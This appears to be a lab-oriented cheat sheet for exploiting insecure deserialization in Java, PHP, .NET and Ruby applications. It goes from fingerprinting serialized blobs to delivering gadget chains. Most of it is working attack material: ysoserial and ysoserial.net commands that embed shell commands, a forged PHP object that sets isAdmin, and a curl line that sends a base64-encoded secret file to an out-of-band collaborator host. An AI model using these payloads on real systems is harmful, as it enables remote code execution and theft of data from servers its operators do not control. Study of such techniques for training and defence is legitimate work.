# Insecure Deserialization

[← Back to index](../README.md) · Stage 3 (read the file)

When an app rebuilds objects from attacker-controlled bytes, a crafted object can trigger code during reconstruction — usually RCE, which reads `/home/carlos/secret` for you.

> **The one rule:** **Fingerprint** the format → **confirm** it's deserialized (a URLDNS/Collaborator probe proves the sink at zero risk) → pick the **gadget chain** for that stack → **deliver** it. Never fire a chain blind.

## Decision tree

```mermaid
flowchart TD
  A["Find a serialized blob: cookie / field / token"] --> B{"Fingerprint the bytes"}
  B -->|rO0 or AC ED| JAVA["Java"]
  B -->|O: or a:| PHP["PHP"]
  B -->|AAEAAA or __type| NET[".NET"]
  B -->|BAh| RUBY["Ruby"]
  JAVA --> JC{"Confirm: URLDNS to Collaborator"}
  JC -->|hit| YSO["ysoserial gadget chain"]
  PHP --> PC["Craft magic-method object"]
  NET --> NG["ysoserial.net gadget"]
  YSO --> RCE["RCE: cat /home/carlos/secret"]
  PC --> RCE
  NG --> RCE
```

## 1. Spot & fingerprint

| Stack | Looks like | Notes |
|---|---|---|
| Java | `rO0AB...` (base64) / `AC ED 00 05` | Most common; base64 or base64+gzip |
| PHP | `O:4:"User":...` / `a:2:{...}` | Human-readable; `O:`=object, `a:`=array |
| .NET | `AAEAAAD/////` / JSON `__type` / `VIEWSTATE` | BinaryFormatter / Json.NET / LosFormatter |
| Ruby | `BAh...` (base64) / `\x04\x08` | Marshal format |

## 2. Confirm it's deserialized

- **Tamper test:** change a property/byte and resend; an error or changed behaviour proves parsing. (PHP: editing a readable `admin` flag sometimes escalates on its own.)
- **Zero-risk probe (Java):** URLDNS has no dependencies — a DNS hit confirms the sink without running code.

```bash
java -jar ysoserial.jar URLDNS "http://ID.COLLAB/" | base64
```

## 3. PHP object injection

```php
O:4:"User":2:{s:8:"username";s:6:"carlos";s:7:"isAdmin";b:1;}
// edit property values; fix each string's s:N: byte count
```
- Trigger a **magic method**: `__wakeup()` (on deserialize), `__destruct()` (cleanup), `__toString()`.
- Chain a gadget class present in the app (often leaked via source / `.git`). No source → **PHAR** deserialization via a filesystem function.

## 4. Java with ysoserial

```bash
java -jar ysoserial.jar CommonsCollections4 \
  'cat /home/carlos/secret > /var/www/images/s.txt' | base64 -w0
# rotate chains if the lib is unknown:
# CommonsCollections2/3/4 · CommonsBeanutils1 · Hibernate1 · Jdk7u21
```
Match the original transport encoding (base64, gzip). **Java Deserialization Scanner** / **GadgetProbe** help narrow the chain.

## 5. .NET & Ruby

```bash
# .NET
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cat /home/carlos/secret"
# Ruby — a version-appropriate universal Marshal gadget
```

## 6. Turn RCE into the file read

```bash
cat /home/carlos/secret > /var/www/images/s.txt   # then GET /image?filename=s.txt
curl https://ID.COLLAB/?d=$(cat /home/carlos/secret|base64)   # out-of-band
```

## Troubleshooting

- **Fired blind, nothing** → confirm with URLDNS first; the chain may not match the classpath.
- **Wrong chain** → rotate CommonsCollections2/3/4, BeanUtils; use GadgetProbe.
- **Encoding mismatch** → re-apply the exact base64/gzip/URL encoding of the original blob.
- **PHP length prefixes** → fix `s:N:` byte counts after editing a string.
- **No command output** → expected; write to the webroot or exfil via Collaborator.
